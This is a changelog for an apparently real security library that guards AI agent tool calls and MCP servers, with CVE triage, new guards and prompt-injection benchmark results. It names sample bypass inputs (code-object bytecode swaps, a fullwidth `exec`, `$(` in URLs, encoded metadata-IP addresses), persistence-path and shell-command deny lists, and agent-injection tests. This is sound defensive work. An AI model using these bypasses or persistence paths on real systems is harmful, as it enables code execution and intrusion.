- Preset OWASP tags against the current OWASP MCP Top 10: `untrusted_tool_output_defaults` MCP08 to MCP06 (prompt injection via contextual payloads); `mcp_schema_2020_12_contract_defaults` MCP08 to MCP03 and `dns_rebinding_safe_url_defaults` MCP06 to MCP05, the nearest categories (the page names neither JSON Schema nor SSRF).
- The OWASP Agentic matrix re-verified on 2026-11-10: no mapped module changed since 2026-11-03, and a fresh block-rate run reproduced every slot.
- Benchmarks re-run on 2026-11-10, not re-dated: the AgentDojo bound (524/609 = 86.0%, every suite identical) and the MCPTox replay (every figure identical; `replay_summary.json` committed beside its block for the first time, and `tests/test_mcptox_published.py` passed 8/8 in a Linux container) (#462); block-rate (100% / 0%, p50 0.0031 ms), `sandbox=True` parity, ToolPrivBench and conformance (22/22). The gateway and harness rows stay 2026-11-03.
- README synced with the code (#462): a new "Irreversible actions" section (approvals bound to the call, the approval ledgers, `EffectGuard`, the contradiction gate, and what none of it can do), and 19 claims an audit found false or stale corrected, among them "Everything except validation is off by default" (sanitising and the audit log are on), "Validation overhead ~3µs" (that is the policy check, now labelled so), the `gpt_5_5_spud_agent_defaults` preset name and the `airlock doctor` description. The adapter count is modules (16) for 12 frameworks.
- `CITATION.cff` cites 0.10.32 (#462).

### Fixed

- `create_secure_mcp_server(pin_guard=...)` raised `AttributeError` on FastMCP 2.x, which `[mcp]` allows: 2.x has `get_tools()` and no `list_tools`, and its `get_tool` raises `NotFoundError`. Both shapes are read; verified against fastmcp 2.14.7.
- The benchmark freshness gate told a stale row to move to `_last verified <old date>_`, which it then refused again. Its message now says no marker exempts a row.
- `benchmarks/vs_gateway/gateway_harness/regen.py` wrote a run whose benign controls the gateway refused (the echo image unbuilt) as a measurement; it refuses to write one.
- Docstrings that claimed more than the code: `owasp_mcp_top_10_2026_policy` listed `download_*` (it denies `download_plugin_*` and `load_extension_*`), and `audit_otel` showed `AirlockConfig(audit_otel_enabled=True)`, which is never applied; it shows `OTelAuditExporter`.
- Test isolation: CLI tests left structlog configured against a closed capsys stream, so a later test that logged at ERROR failed with "I/O operation on closed file", depending on order. An autouse fixture restores the configuration after each test (#462).

### CVE triage

- **CVE-2026-117558, -117559, -117560, -117561, -117567, -117569 and -117573** (ai-sdlc `repo`, DroidMind, ATXP, sf-mcp, esp-mcp, Kali-GPT, hagent `args`; #384, #385, #386, #387, #388, #390, #391): in scope; `ToolArgSinkGuard` (0.10.28) already refuses the metacharacter forms, and `tool_arg_sink_defaults` claims them. Seven second-defence fixtures that pin where the guard stops (option-shaped values, `$NAME`) (#463).
- **CVE-2026-117568** (mcp-ffmpeg `videoPath` / `outputDir`, no triage issue): in scope, partial; `$()` and backticks are refused by default, the closing double quote only with `extra_metachars={'"'}`, which the preset cannot set. A second-defence fixture (#463).
- **CVE-2026-59176** (functype-mcp-server `version` into `pnpm add`, #395): in scope; `ToolArgSinkGuard(installer_args=...)` refuses every package alias, and the shell screen alone does not. A second-defence fixture; the complete fix is upstream in 1.4.4 (#463).
- **CVE-2026-119050** (Agno PandasTools `getattr`, no triage issue: the watcher drops the record): in scope, partial; `dispatch_args` (0.10.29) refuses `read_pickle` and the other readers under an allowlist or the default denylist, which still admits `query`. A second-defence fixture (#463).
- **CVE-2026-119025** (`open` on Windows and WSL, #399): in scope, partial; the OAuth metadata URL screen (0.10.29) and `SafeURL` refuse `$(` in a discovery URL; `open` itself and extra metadata fields are out of reach. A second-defence fixture; the complete fix is upstream in `open` 11.0.0 (#463).
- **CVE-2026-118378** (Tabularis `describe_table` `table_name`, #393): in scope, partial; strict validation refuses the stacked statement only when the tool declares an identifier shape, a `table_name: str` gets no protection, and the read-only bypass is Tabularis's own. A second-defence fixture; the complete fix is upstream in 0.28.0 (#463).
- The catalog counts 73 regression modules and 73 distinct CVEs (65 with a row of their own, 8 in umbrella modules) (#463).

## [0.10.32] - 2026-11-10

Places a guard read past what it was handed: a JSON-RPC id's type, a listing's later
pages, a redirect URI's fragment, a tenant id that names no tenant, a metadata document's
issuer, a protected resource's `resource` and an encoded `Mcp-Name`. `EvalRCEGuard` also
refuses a string that builds or fetches a Python code object (CVE-2026-123783 class). This
release also carries the two egress defences from #451.

### Security

- Protected resource metadata bound to the MCP server the client asked for (RFC 9728 section 3.3, CVE-2026-123272 in mcp-go and CVE-2026-123271 in ChatCLI). `ProtectedResourceMetadata` takes no URL, so a document whose `resource` named another MCP server on the same authorization server parsed with no error, and a client that sent that value as the RFC 8707 resource indicator got a token minted for the other server. New: `ProtectedResourceMetadata.from_discovery(document, *, resource_url)`, `validate_protected_resource(metadata, *, resource_url)` and `ResourceMismatchError`. The comparison uses the token audience check's key, so a trailing slash, a default port and case in the scheme and host are forgiven and nothing else is; a `resource` must also pass the metadata URL screen and hold no userinfo. The constructor is unchanged, so a client has to move to `from_discovery` to get the check, and it should send the MCP server's own URL as the `resource` parameter whatever the document says. Regression fixtures for both CVEs.
- `EvalRCEGuard` refuses arguments that build or fetch a Python code object (`CodeType`, `FunctionType`, `LambdaType`, `__code__`, `co_code`, `gi_code`/`cr_code`/`ag_code`/`f_code`, `marshal.loads`); CVE-2026-123783 regression fixture. A payload that called no eval-family function could take a code object, swap its bytecode with `.replace(co_code=...)` or build one with `types.CodeType(...)`, and call the result, and all of them passed. Closing the class also takes `.codeobj`, `.replace(co_*=)`, `codeop`, `compile_command`, `source_to_code`, `gc.get_referents`, `inspect.getmembers`, `iscode` and `sys.monitoring`, since `type(c)(...)` needs no name once any code object is in hand. The refusal is `DENY_EVAL_SINK` with `matched_sink="code_object"`, on by default, and `extra_sinks` cannot turn it off. A string that assembles a name at runtime through something other than `getattr(` still passes: the defence for that is isolation, and the docs say so. `CodeType` and `FunctionType` match as whole words anywhere, so a string argument holding JSON with a `"CodeType"` key is refused too.
- `EvalRCEGuard` reads identifiers the way Python does (NFKC, PEP 3131). `ｅｘｅｃ('x')` in fullwidth letters runs `exec` and matched no sink.

### Added

- Malware advisories in the publish-window guard. `load_blast_list_from_advisories(paths)` reads GitHub REST malware advisories and OSV records (osv.dev exports and OpenSSF `MAL-*` records, a `.zip` included) offline into a `MalwareBlastList`: exact releases as pairs, and packages whose every version is malicious (`> 0`, `>= 0`, or OSV `introduced: "0"`) as whole packages. Another ecosystem, a version range and an OSV record that is not malware are counted in `skipped` and `skipped_by_reason`; a malformed document raises `ValueError` naming the file and field. `OIDCPublishWindowGuard` takes `blocked_packages`, `advisories` and `installs_from`: a package argument or npm tarball URL naming a blocked package is refused whatever the version, or with none, and the refusal names the advisory. `installs_from` (`"npm"`, `"pypi"` or `"any"`) is required with `blocked_packages`, because npm malware squats real PyPI names (589 of them across GitHub's feed, `pydantic` and `typing-extensions` among them) and a bare package name does not say which registry it is for. `scripts/refresh_malware_blast.py` writes the dated snapshot, `load_malware_blast_snapshot()` reads the newest, and `npm_oidc_publish_window_guard_defaults` now carries it (`include_malware_feed=False` leaves it out). The shipped `data/malware_blast_2026_11_10.json` holds the 1,485 advisories published since 2026-10-11 (2,772 entries), including GHSA-hh7j-5m3j-23pf (`@ethersphere/bee-js` 13.3.0) and GHSA-gq67-8gph-p33v (`@openyard/vetcode` 0.3.0 and 0.3.1), which the guard allowed until now. With `blocked_packages` empty the guard behaves as before.
- `list_all_tools_pinned(session, guard, *, on_drift="raise", max_pages=100)`: reads every page of `tools/list`, then runs `admit_tools_list` once on the combined listing. `list_tools_pinned` checks one page per call, so a tool listed on pages 1 and 2 read as clean twice and the later definition could shadow the earlier one (the shape of modelcontextprotocol/python-sdk#3813, there a resource template overwritten by its duplicate). Here that tool is a duplicate, and `missing` covers the whole listing. A cursor seen twice, a cursor that is not a string, a page that is not a listing, more than `max_pages` pages and a session that cannot follow a cursor raise `ToolListingDriftError`, with `enforce` off too. The cursor goes in the way the session's signature takes it (`params=` or `cursor=`), and comes out of `next_cursor` (mcp 2.x) or `nextCursor` (mcp 1.x). A FastMCP `Client` is read through `list_tools_mcp`, because its `list_tools()` stops at a repeated cursor with only a warning (FastMCP 3 and 4) or returns page 1 (FastMCP 2).
- `EndpointPolicy.allowed_url_prefixes`: a path-scoped egress allowlist (`scheme://host[:port]/path/`). A URL is refused unless one entry matches on scheme, host and port and the URL's path, with dot segments and servlet path parameters (`..;`, `%2e%2e;x`) resolved, stays under the entry's path at a segment boundary; `%2f` / `%5c` / backslash / `%00` in the path is refused outright. CVE-2026-120492. Default empty keeps host-only behaviour (#451).

### Changed

- `RequestWindow.active` is now `set[str | int]`, and `begin_client_request`, `end_client_request`, `client_request_window` and `check_elicitation_solicited` take `str | int`. Behaviour change: pass each id as JSON-RPC sent it. A host that begins `7` and checks `"7"` is now refused `foreign_request_window`.
- `consolidate_memory` refuses a path outside the tenant's root (`AutoMemoryCrossTenantError`). Its docstring always required that and nothing checked it, so an entry could be signed for one tenant at a path inside another's root.
- `ToolListingDriftError` says what is wrong with a listing it cannot read, and keeps "not admitted by the pins" for tools the pins refused.
- An allowlisted internal host that resolves to the cloud metadata address is refused: `SSRFEgressGuard.allow_internal_hosts` resolves a name before trusting it, and `validate_endpoint` refuses an `allowed_endpoints` host whose address is metadata (`allow_metadata_urls=False`). Behaviour change: a name on the allowlist that a DNS answer points at `169.254.169.254` / `fd00:ec2::254` no longer reaches it; a metadata IP literal in the allowlist stays allowed (#451).
- Benchmarks re-run. Block-rate, `sandbox=True` parity, ToolPrivBench and conformance on 2026-11-07, results unchanged; block-rate p50 now reads ~3µs (1.7µs on 2026-10-03; under equal load on this host today, v0.10.31 reads 3.1 to 3.3µs and this release 3.4 to 3.5µs). The gateway head-to-head on 2026-11-03, unchanged. Harness injection on 2026-11-03, partial: `codex` stopped after 41 of 72 cells at its plan's usage limit, so its benign control is 0/5, and `cursor-agent` errored on every cell. The last complete harness matrix stays 2026-10-03.
- A plain `Mcp-Name` a header cannot carry is refused as `malformed_name_header`, even when it matches the body: a character outside visible ASCII, space and tab, or whitespace at either end. A client must encode those, and the spec lists invalid characters as a validation failure. A plain value shaped like the encoded form is read as encoded, as the spec has it, so a literal `=?base64?ZWNobw==?=` no longer matches a body name spelled the same way. The audit event gains `header_name_decoded` beside the raw `header_name`.

### Fixed

- The elicitation request window keyed ids by `str()`, so JSON-RPC requests `7` and `"7"` shared one slot: begin both, end `"7"`, and the window read as closed while `7` still ran. An elicitation claiming `"7"` also passed while only `7` was in flight. Ids now keep their type (the coercion of modelcontextprotocol/python-sdk#3807, there in the dispatcher's in-flight table). A bool, a float, null or anything else that is not a string or an integer raises `ElicitationProvenanceError` (`invalid_request_id`) from all three calls, since Python hashes `True` like `1` and `7.0` like `7`.
- `validate_redirect_uri` accepted `https://app.example/cb#frag` and `http://localhost:8080/cb#frag`. RFC 6749 section 3.1.2: "The endpoint URI MUST NOT include a fragment component." A fragment now raises `RedirectURIError`, a bare trailing `#` included; an escaped `%23` stays allowed. modelcontextprotocol/typescript-sdk#3142 reports the same gap in a registration handler.
- `AutoMemoryAccessPolicy(tenant_id="")` was accepted. Its root is `/memory//`, so `/memory//x.md` passed the scope check and landed in a root no tenant owns. `AutoMemoryAccessPolicy` and `consolidate_memory` now raise `AutoMemoryTenantIdError` (new, exported from the package root) for an id that is not a string, is empty, is only dots and whitespace, or holds `/`, `\` or NUL. The last group matters too: tenant `"a/b"` had the root `/memory/a/b/`, inside tenant `"a"`'s root, so `"a"` passed the scope check for `"a/b"`'s notes. `guarded_read` and `guarded_write` read the id again on each call, since the dataclass is mutable, and refuse a path that is not a string instead of raising `AttributeError`.
- Metadata issuer checked against the discovery URL (RFC 8414 section 3.3). `AuthorizationServerMetadata` takes no URL, so a document naming `https://decoy.example.net` parsed with no error, and `validate_authorization_response_iss` then passed with `metadata.issuer` as `expected_issuer`: once the unchecked issuer is the expected value, the `iss` check cannot catch the mix-up. New: `AuthorizationServerMetadata.from_discovery(document, *, discovery_url)`, `validate_metadata_issuer(metadata, *, discovery_url)` and `issuer_from_discovery_url(url)`, which inverts each well-known form on MCP 2026-07-28's discovery page. The constructor is unchanged, so a caller has to move to `from_discovery` to get the check. The comparison forgives trailing slashes, through the normalizer the `iss` check uses, and nothing else. `docs/guide/oauth-issuer.md` says which URL to pass and what the check does not decide.
- `Mcp-Name` base64 form decoded, malformed form refused with its own reason. `validate_header_body_integrity` compared the raw header, so `=?base64?ZWNobw==?=` for a tool named `echo` was refused as `name_mismatch`, and so was `=?base64?\xe9?=`. It now decodes the value before comparing, and a payload that is not base64, not canonical or not strict UTF-8 is refused as `malformed_name_header` (new).
- `EvalRCEGuard` exempted a whole string once any `parse_expr` call in it pinned `local_dict=` or `global_dict=`, so `parse_expr(x); parse_expr("1", local_dict={})` passed, and a pin inside a string literal counted. Each call now needs its own pin. The same pattern was quadratic: 1 MB of `parse_expr(` held the guard for about six minutes.
- The harness-injection renderer called a harness that errored on every cell a "choice not to run the planted script" and rated it interpretable: 0 of 0 cells read as finishing every cell. It now says the harness measured nothing.

## [0.10.31] - 2026-11-02

A code-execution tool whose sandbox leaves a host bridge reachable is the
CVE-2026-120338 class: caller-supplied Python in a Pyodide-on-Deno sandbox read
and wrote files as the server user and persisted by writing a `.pth` into the
server venv. Two second-defences at the argument seam (#447). Neither is a
substitute for upgrading the sandbox runtime; a bridge assembled at run time
inside the sandbox is out of a syntax-shape screen's reach.

### Added

- `CodeSandboxBridgeGuard` and `code_sandbox_bridge_defaults()`: refuse a code-execution tool's argument when it reaches out of its sandbox to the host runtime (`from js import` / `import js` / `js.Deno` / `pyodide.ffi` / `pyodide.code`, the `Deno.*` filesystem, process and network calls, the Node `child_process` bridges). CVE-2026-120338 (CNA JFrog, CVSS 3.1 10.0, CWE-94/269/693): a generative-UI tool ran caller-supplied Python in a Pyodide-on-Deno sandbox whose host API was reachable and whose Deno process held read, write and network permission. The preset scopes the guard to the code-execution tool class (`generate_prefab_ui`, `run_python`, `execute_python`, `execute_code`, `code_interpreter`, `run_code`) and recommends `AirlockConfig(startup_hook_check="warn")`. Walks string arguments like `EvalRCEGuard`, refusing input it cannot fully inspect.

### Changed

- The default `SafePath` validator refuses Python startup hooks: a `.pth` file under a `site-packages` or `dist-packages` directory, `sitecustomize.py` and `usercustomize.py` (`PERSISTENCE_DENY_PATTERNS`). Python runs an `import` line in a site `.pth` at every interpreter start, the CVE-2026-120338 persistence step. `.pth` is scoped to site directories so a PyTorch checkpoint named `*.pth` elsewhere stays allowed. Pass `deny_patterns=` to opt out.

## [0.10.30] - 2026-11-01

The default `SafePath` validator refuses the paths an agent writes to persist or to change
what its IDE runs next, and matches its deny patterns against the path Windows opens as
well as the path as written (#442). A write made through an argument that is not
`SafePath`-typed, an extension install and an IDE's own browser are outside it.

### Added

- `PERSISTENCE_DENY_PATTERNS` and `AGENT_CONFIG_DENY_PATTERNS`, exported from `agent_airlock`, both in `DEFAULT_PATH_DENY_PATTERNS` and matched whatever the case: launchd jobs, the crontab spools and `/etc/cron.*`, systemd unit directories, the Windows Startup folders, shell start files and `authorized_keys` anywhere; `.mcp.json`, `~/.claude.json`, `.claude/settings.json`, `.claude/settings.local.json`, `.cursor/mcp.json`, `.vscode/mcp.json`, `.vscode/tasks.json`, `~/.gitconfig` and `~/.config/git/config`. The trojanized `anthropic.claude-code` build on the Cursor marketplace (29 Oct 2026) persisted through `authorized_keys`, a LaunchAgent and a crontab.
- Deny patterns are also matched with each path component's trailing dots and spaces dropped, the path Windows opens, in `SafePathValidator` and `FilesystemPolicy`: `.ssh./id_rsa`, `.mcp.json.` and `.env ` passed (the shape of CVE-2026-103572).

### Changed

- The default `SafePath` validator refuses paths it allowed in 0.10.29. Pass `deny_patterns=` to opt out.

## [0.10.29] - 2026-11-01

An outside review of 0.10.28 sent a work order, done here as 29 pull requests (#409 to
#438): fixes where a check failed open or the docs said more than the code did, and
features asked for in public issues on the frameworks Airlock runs under. Each has
regression tests, most in `tests/test_*_0_10_29.py` modules. Three of the fixes are published as security advisories: GHSA-52hc-jp32-qrr3 (path containment, reported by Goblohan), GHSA-frh2-wmph-r344 (`SafePathValidator`'s relative path) and GHSA-x5gw-p3qx-957x (`EndpointPolicy` and alternate address encodings).

The new call-path steps are all off until a policy or config sets them: 0.7 a halted run,
2.1 a delegated run's ceiling, 2.3 loops, 2.4 source to sink, 2.76 secrets in arguments,
2.77 shell commands, 4.5 argument leases and 6.5 at-most-once dispatch, and the decision
log written before dispatch. `src/agent_airlock/CLAUDE.md` describes each.

### Security

- Path containment holds at the open: `open_contained` / `open_contained_file` walk the checked path from the allowed root with `O_NOFOLLOW` at each component, so a directory swapped for a symlink after the check is refused instead of followed (GHSA-52hc-jp32-qrr3, reported by Goblohan). `validate_path` no longer claims to be atomic.
- `SafePathValidator(root_dir=...)` returns the path under the root it checked, not the relative input that `open()` resolved against the working directory (GHSA-frh2-wmph-r344).
- With `allow_symlinks=False`, the symlink walk covers the ancestors of a file that does not exist yet, and refuses on an error it cannot read past instead of passing.
- `EndpointPolicy` checks every IP a host stands for: decimal, hex, octal, short and IPv6-transition encodings of loopback, private and metadata addresses (`http://2130706433/`, `http://0xa9fea9fe/`, `http://127.1/`) were admitted by a default policy (GHSA-x5gw-p3qx-957x).
- `EndpointPolicy` resolves a hostname it would admit and refuses an internal or missing answer (`resolve_hostnames`, `deny_on_resolution_failure`, `resolver`); a name the allowlist refuses is never looked up.
- An approval that cannot be read (an approver that raised, an answer that is not an `OversightResponse`, a verdict outside `OversightVerdict` such as the string "grant") is refused as the new `policy_indeterminate` block reason, not as a human's denial.
- `escalation_timeout_seconds` is enforced: the approver runs in a worker thread, no answer in time is refused as `escalation_timeout`, and a late GRANT is dropped. On an async tool the event loop keeps running while the approver decides.
- `SecurityPolicy` rejects `allowed_tools` / `denied_tools` that are not a list or tuple of str: `allowed_tools=None` admitted every tool.
- An approval binds to the call it approves. `OversightRequest` carries `args_digest`, a masked `args_preview`, `agent_id`, `session_id`, `policy_digest` and `expires_at`; a response echoing another `args_digest`, or a granted call whose arguments changed while the approver decided, is refused as `policy_indeterminate`. `authorize_once` grants are spent under a lock and shared by `with_metadata()` clones, which copied them. Raised in agno-agi/agno#10600 and google/adk-python#7148.
- A validation refusal names the field and the type it got (`input_type`), not the value: `repr(value)` went to the model, a key sent to the wrong argument included.
- A policy resolver or approver that raised is named by its exception type in the refusal; its message goes only to the log, masked. An escalation refusal no longer quotes the `escalate_tools` pattern.
- Log lines that carry an argument value (a refused path or URL) write it masked and cut to 200 characters.
- MCP tool results (`mcp.types.CallToolResult`, FastMCP's `ToolResult`) are masked: text blocks, `structuredContent` and `_meta`, FastMCP's raw wire copy included. They were returned unmasked like any other object.
- The Anthropic adapter masks a serialized model result before it becomes `tool_result` text: `model_dump` sent `Field(repr=False)` fields unmasked.

### Added

- `ToolArgSinkGuard(dispatch_args=...)`: an argument that names a function the tool calls must hold one identifier its allowlist names or, with an empty allowlist, one `DEFAULT_DISPATCH_DENY` does not match (private names, `*pickle*`, `read_*`, `to_*`, loaders, `eval` and `exec`, process spawning, imports, attribute access). Verdict `deny_dispatch_name` under block reason `tool_arg_sink`. CVE-2026-119050: Agno's PandasTools passed a model-chosen `read_pickle` to `getattr(pandas, ...)`, a plain identifier no other check read. New preset `reflection_sink_defaults(dispatch_args=...)`, warn mode first (CWE-470).
- `CostTracker.check_admission(estimate=None)` refuses a call before it runs when a session limit is reached, the budget was exceeded, or the estimate would cross a limit; `track()` calls it on entry and takes `estimate=`.
- `BlockReason.POLICY_INDETERMINATE`, `ViolationType.EMPTY_ALLOWLIST`, and the `policy_indeterminate` log event; `requires_human_oversight` emits `oversight.indeterminate`.
- `rule_id` and `policy_layer` on every refusal's audit record, and as operator-only fields on `AirlockResponse` (never in `to_dict()`); `audit.masked_for_log`.
- `AirlockConfig(withhold_unmaskable_output=True)` refuses, as `output_unreadable`, a result whose detected secret or PII cannot be masked in place; on in the CVE-2026-21520 and CVE-2026-75130 presets.
- `agent_airlock.approvals`: `args_digest`, `StandingGrant`, and the `ApprovalLedger` protocol with `InMemoryApprovalLedger` and `SQLiteApprovalLedger`. `SecurityPolicy(standing_grants=..., approval_ledger=...)` admits an escalated call by an operator's standing grant or by an approval claimed from the ledger (one call per approval, across processes with SQLite) before asking the approver. `authorize_once` takes `args_digest` and `ttl_seconds`.
- `SecurityPolicy(effect_guard=EffectGuard())` runs each side-effecting call at most once, keyed on the `tool_call_id` the host puts on the call's context: a replay of a committed call returns the stored value without running (audited `effect: "replayed"`, and a `replayed` outcome in the decision log), and one of a pending or unknown call to a tool that is not `@reversibility("reversible")` is refused with the new `effect_status_unknown`. Each guarded call gets `get_current_context().idempotency_key`. `require_approval_for_irreversible` and `target_args` cover irreversible tools. Raised in modelcontextprotocol/modelcontextprotocol#3394 (arjun2075's reproduction, ported as a test) and BerriAI/litellm#43153.
- `@reversibility("reversible" | "costly" | "irreversible")`, read through the `__wrapped__` chain like `@requires`; untagged is irreversible to the effect guard.
- `AirlockResponse.retryable` says whether a retry can pass: `false` for a kill switch, a startup hook, a spent budget, an exceeded amplification budget, a denied escalation, an indeterminate policy, a halted run, a spent run budget, an effect of unknown status and a tool the policy does not allow; `true` for a validation error, a shell or installer argument refusal, a secret or personal data in an argument and a rate limit (after `metadata.reset_seconds`).
- `SecurityPolicy(rate_limit_mode="all")` needs a token from every matching pattern, `rate_limit_scope="agent"` keeps a bucket per agent, and `AmplificationBudget(max_wall_seconds=...)` caps a run's wall-clock time from its first call. Raised in IBM/mcp-context-forge#6230 and pydantic/pydantic-ai#8839.
- `SecurityPolicy(argument_secret_guard=ArgumentSecretGuard())` screens every string argument for secrets and personal data before the tool runs (step 2.76), refusing with the new `argument_secret` (argument and kind named, never the value) or, in `mask` mode, masking a top-level keyword string, which the later gates, the decision record and an approval then read. The preset `argument_secret_defaults()` covers memory-write tools. On the vendored mem0#7283 corpus it catches 5 of 23, with no false positive. Raised in BerriAI/litellm#46454 and mem0ai/mem0#7283.
- `SensitiveDataType.ENV_DUMP` masks every value of three or more secret-named `KEY=VALUE` lines or JSON keys; `AirlockConfig(strip_hidden_html=True)` removes HTML no reader sees from string results.
- `AirlockConfig(decision_log=DecisionLog(path))`: `@Airlock` writes each call's decision to the hash-chained log before the tool runs (digests of the policy, the arguments and the decision context, the verdict, the rule and the call-path step that refused), refused calls included, and its outcome after, naming the decision's hash. An admitted call whose decision cannot be written is refused as `policy_indeterminate`. Raised in cosai-oasis/ws4-secure-design-agentic-systems#200 and CycloneDX/specification#1016.
- `DecisionLog.checkpoint()` and `prune()` keep a pruned log verifiable from an HMAC-signed chain head, and `verify()` checks every checkpoint the records cover; `airlock-conformance` takes `--checkpoint-key-env`.
- Audit records of a call that stripped ghost arguments name them (`stripped_args`) and keep the arguments as sent, masked (`requested_args_preview`).
- `@source(trust="untrusted")` and `@sink` tool tags, and `SecurityPolicy(data_flow_policy=DataFlowPolicy(on_sink_after_source="deny" | "escalate"))`: a sink called after an untrusted source completed in the same run is refused or escalated (step 2.4) until the host calls `clear_taint()` on the run's context, and one called outside any run is refused. The taint is the run's, so output derived from the untrusted content stays tainted; `serialize_batch=True` makes a sink wait for the run's sources still running. Raised in pydantic/pydantic-ai#11756 and MervinPraison/PraisonAI#5061.
- A call's output carries a provenance tag (`trust`, `source`, `crossed_boundary`) on its audit record and `return_dict` envelope when something untrusted touched it.
- `ToolDefinitionPinGuard.check_listing()` judges a whole `tools/list` result (a tool never approved, drifted, listed twice or unreadable is refused), and `admit_tools_list()` / `list_tools_pinned()` are the client-side calls for every listing, with or without `list_changed`. `create_secure_mcp_server(..., pin_guard=...)` refuses to start while one of the server's own tools is not admitted, lists only admitted tools and refuses a call of any other; `tool_definitions()` and `check_server_tools()` support it. `guard.pin()` loads a stored pin and `guard.pins` lists them with their version. Raised in openai/codex#36381 and CycloneDX/specification#1016.
- `airlock policy coverage --module PKG --policy MODULE:NAME` classifies every `@Airlock` tool of a package under a policy (allowed by name or pattern, denied, escalated, or admitted only because `allowed_tools` is empty) and exits 1 on the last; `agent_airlock.testing.assert_policy_covers(tools, policy)` is the same check in a test. Raised in OpenHands/OpenHands#17055.
- `SecurityPolicy(run_guard=RunGuard(...))`: a refusal whose block reason is in `halt_on` (`kill_switch` and `policy_indeterminate` by default), or any refusal of an `irreversible_tools` match, halts the run, and every later call in it is refused with the new `run_halted` reason (step 0.7), whatever its own policy. A block of 1 to 5 calls repeated five times refuses the call that completes it with a nudge, and the next repeat halts the run (step 2.3). `AirlockContext.halted`, `halt_reason` and `halt(reason)`. Raised in openai/openai-agents-python#5351 and prime-radiant-inc/evener#94.
- `SecurityPolicy(shell_command_policy=ShellCommandPolicy(allow=..., ask=..., deny=...))`: an agent shell tool's command is split by a POSIX quoting scanner (never a shell), followed through `env`, `xargs`, `find -exec`, `git -c`, `sh -c`, `python -m`, `sudo` and the other wrappers to what it launches, and allowed, escalated or refused by rule (step 2.77); a denial depends only on the command, and what cannot be followed (substitution, inline code, a program read from stdin, an unknown wrapper option, `PATH=` / `LD_*` / `GIT_*`) is refused. The preset `shell_command_defaults()` allows read-only git, `rg`, `ls` and `cat`, asks before `git push`, `git commit` and `sudo`, and denies recursive `rm`, force pushes, `find -delete` and `rg --pre`. Raised in langchain-ai/langchain#40197 and pydantic/pydantic-ai#9015.
- Delegation: `SecurityPolicy.narrow(...)` returns a copy that can only admit less (allowlist intersected, deny patterns added, rate limits and the call budget lowered), and `is_subset_of(parent)` checks any policy against a parent, the 0.10.29 rate and budget settings (`rate_limit_mode`, `rate_limit_scope`, `max_wall_seconds`, `max_sessions`) included. `AirlockContext.delegate(child_policy)` refuses a wider child and otherwise issues a one-use `DelegationLease`; every call in the child's run must pass its delegation chain, the parent's policy included (step 2.1). Raised in openai/codex#36381.
- `@lease_scoped(arg=..., capability=..., engine=...)`: an argument outside the target glob of every lease its caller holds for the capability is refused before the tool runs, and the use is then metered through `CapabilityCapEngine.check_and_use` (step 4.5). A delegated child can be granted leases within its parent's for its run. Raised in modelcontextprotocol/modelcontextprotocol#3354.
- `run_budget(max_depth=..., max_turns=..., hard_stop=...)`, `nested_run()` and `spend_turn()`: a run tree's remaining depth and turns ride a ContextVar, each nested run takes a level and draws its turns from what is left, and running out comes back to the calling agent as a failed tool result (`run_budget_exhausted`), raised only for a root's `hard_stop`. Raised in openai/openai-agents-python#5453.
- `ToolOutputTrustGuard(on_flag="envelope" | "typed_error" | "abort")` chooses what a flagged tool output gets: returned enveloped (the default), refused with the guard's fix_hints, or refused with the run halted; none puts a placeholder where the output was, which made agents call the same tool again in a loop. `AirlockConfig(output_trust_guard=...)` runs the guard on every `@Airlock` result after masking, streamed values included (`output_untrusted`, or `run_halted` for `abort`). Raised in google/adk-python#6966.
- `PydanticAIAdapter(defer_escalations=True)` turns a call the policy escalates into a pydantic-ai deferred approval: `ApprovalRequired` is raised before Airlock runs, so the call spends nothing, and an approved resume is admitted through the policy's `approval_ledger`, spending its rate-limit token like any call; a replayed approval is not recorded. Calls pydantic-ai rejects before any tool runs (`unknown_tool`, `unavailable_tool`) are logged with their retry count and a final record (`log_tool_rejections`). A `RunContext` is not part of an approval's digest, which covers what the model wrote. Raised in pydantic/pydantic-ai#9015, #9085 and #8839.
- LangGraph at the ToolNode: `airlock_wrap_tool_call` / `airlock_awrap_tool_call` (and `airlock_middleware` for `create_agent`) run each tool call through Airlock, built from the tool's model-facing schema, and answer a refusal or an unknown tool with an error `ToolMessage` without running it; `filter_tools(tools, policy)` drops refused tools before `bind_tools`. `InterruptApprovals` puts an escalation to `interrupt()` and admits the resumed call only on an approval bound by HMAC to its thread, checkpoint, tool call and arguments, spent once from a ledger outside the checkpoint store. Raised in langchain-ai/langgraph#8817, #8818 and #8938.
- OpenAI Agents SDK (`integrations/openai_agents.py`): `InterruptionApprovals` approves or rejects a paused run's tool calls only from the state being resumed, once per call id, and records the approval for the arguments the SDK will call the tool with, claimed at step 2; `airlock_agent_tool` is `Agent.as_tool` with each call a nested run of the run budget and each model call a turn, and `airlock_turn_hooks()` counts the root run's own turns; `airlock_tool_input_guardrail` gives a halted run `raise_exception` and a refused call `reject_content`. Raised in openai/openai-agents-python#5413, #5453 and #5351.
- Google ADK: `AirlockAdkPlugin` (`integrations/google_adk_plugin.py`) runs each invocation as one Airlock run (`session_id` `adk-invocation:<id>` when the host set none), logs how it ended (`completed`, `error`, or `cancelled` when the invocation was aborted) and drops its per-run state through the new `SecurityPolicy.reset_run`; a cancel ADK reports to no hook is cleaned up at `close()`. Raised in google/adk-python#7770.
- `agent_airlock.mcp.permission_prompt`: a FastMCP server for `claude -p --permission-prompt-tool mcp__airlock__permission_prompt` that answers Claude Code's permission prompts from a `SecurityPolicy`: a kill-switch freeze denies and ends the run, a malformed request is denied, the policy's lists, time windows and rate limits apply by tool name, and an escalation goes to the approver bound like `@Airlock`'s (the input's `args_digest` and a masked `args_preview`), allowed only on its `GRANT` for that request within its timeout. Raised in anthropics/claude-code#99813.
- `FilesystemPolicy(bind_resolved_paths=True)`: the tool receives the absolute path each top-level `str` or `pathlib` argument resolved to when checked (also `bind_resolved_paths` under `[airlock.filesystem]` in `airlock.toml`); an approval granted before the rebind still admits the call, and the decision record reads the rebound path.
- `NetworkPolicy(block_private_ips=True)`: the airgap refuses connections and datagrams to internal addresses, redirect hops and rebinds inside the tool included; `allowed_private_ips` exempts named addresses.

### Changed

- `AuthorizationServerMetadata` and `ProtectedResourceMetadata.authorization_servers` refuse a URL holding a character RFC 3986 never allows unencoded, or `$(`, and any scheme but https (plain http only on a loopback host). CVE-2026-119025: `open` 7.2.0 before 11.0.0 ran such an `authorization_endpoint` through PowerShell. Metadata naming an http endpoint on another host no longer parses, and both models' validation errors no longer repeat their input.
- `BudgetConfig` rejects negative and NaN limits; entering `track()` raises `BudgetExceededError` for a refused call.
